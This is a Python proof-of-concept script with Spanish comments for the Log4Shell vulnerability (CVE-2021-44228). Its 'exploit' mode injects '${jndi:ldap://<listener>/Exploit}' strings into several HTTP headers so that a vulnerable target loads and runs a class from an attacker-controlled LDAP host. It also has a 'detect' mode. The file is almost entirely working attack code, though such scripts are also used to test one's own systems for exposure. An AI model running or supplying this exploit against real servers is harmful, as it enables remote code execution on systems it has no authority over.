#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
PoC Log4Shell (CVE-2021-44228)
Autor: @m10sec
"""

import requests
import argparse
from colorama import init, Fore, Style
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Inicializar colorama
init()

# --- Funciones de color ---
def ok(msg):    return f"{Fore.GREEN}[+]{Style.RESET_ALL} {msg}"
def info(msg):  return f"{Fore.CYAN}[*]{Style.RESET_ALL} {msg}"
def warn(msg):  return f"{Fore.YELLOW}[!]{Style.RESET_ALL} {msg}"
def err(msg):   return f"{Fore.RED}[X]{Style.RESET_ALL} {msg}"

# --- Banner ---
BANNER = rf"""
{Fore.RED}{Style.BRIGHT}
$$\                          $$\   $$\  $$$$$$\  $$\                 $$\ $$\ 
$$ |                         $$ |  $$ |$$  __$$\ $$ |                $$ |$$ |
$$ |      $$$$$$\   $$$$$$\  $$ |  $$ |$$ /  \__|$$$$$$$\   $$$$$$\  $$ |$$ |
$$ |     $$  __$$\ $$  __$$\ $$$$$$$$ |\$$$$$$\  $$  __$$\ $$  __$$\ $$ |$$ |
$$ |     $$ /  $$ |$$ /  $$ |\_____$$ | \____$$\ $$ |  $$ |$$$$$$$$ |$$ |$$ |
$$ |     $$ |  $$ |$$ |  $$ |      $$ |$$\   $$ |$$ |  $$ |$$   ____|$$ |$$ |
$$$$$$$$\\$$$$$$  |\$$$$$$$ |      $$ |\$$$$$$  |$$ |  $$ |\$$$$$$$\ $$ |$$ |
\________|\______/  \____$$ |      \__| \______/ \__|  \__| \_______|\__|\__|
                   $$\   $$ |                                                
                   \$$$$$$  |                                                
                    \______/                                                 
{Style.RESET_ALL}
        {Fore.GREEN}by m10sec (2025){Style.RESET_ALL} - {Fore.CYAN}Flipador de Tools{Style.RESET_ALL} - {Fore.MAGENTA}m10sec@proton.me{Style.RESET_ALL}

        {Fore.CYAN}Log4Shell Proof-of-Concept - CVE-2021-44228
        {Fore.YELLOW}Modos disponibles: --mode detect | --mode exploit
"""

# --- Función para enviar payload ---
def enviar_payload(url, ip_listener, modo="detect"):
    if modo == "exploit":
        payload = f"${{jndi:ldap://{ip_listener}/Exploit}}"  # Ejecuta clase .class
        print(info("Modo: EXPLOIT — puede ejecutar código remoto si hay clase maliciosa"))
    else:
        payload = f"${{jndi:ldap://{ip_listener}/a}}"  # Solo detección
        print(info("Modo: DETECT — solo se verifica si el servidor hace lookup JNDI"))

    headers = {
        "User-Agent": payload,
        "Referer": payload,
        "X-Api-Version": payload,
        "X-Forwarded-For": payload
    }

    try:
        print(info(f"Enviando payload a {url}..."))
        r = requests.get(url, headers=headers, timeout=10, verify=False)
        print(ok(f"Respuesta HTTP {r.status_code}"))
        print(ok("Revisa tu servidor LDAP o DNS para verificar si hubo conexión saliente."))
    except Exception as e:
        print(err(f"Error al enviar payload: {e}"))

# --- Main ---
if __name__ == "__main__":
    print(BANNER)
    parser = argparse.ArgumentParser(description="PoC Log4Shell (CVE-2021-44228)")
    parser.add_argument("-u", "--url", required=True, help="URL objetivo vulnerable")
    parser.add_argument("-i", "--ip", required=True, help="IP o dominio con listener LDAP o DNS")
    parser.add_argument("-m", "--mode", choices=["detect", "exploit"], default="detect", help="Modo: detect (por defecto) o exploit")
    args = parser.parse_args()

    enviar_payload(args.url, args.ip, args.mode)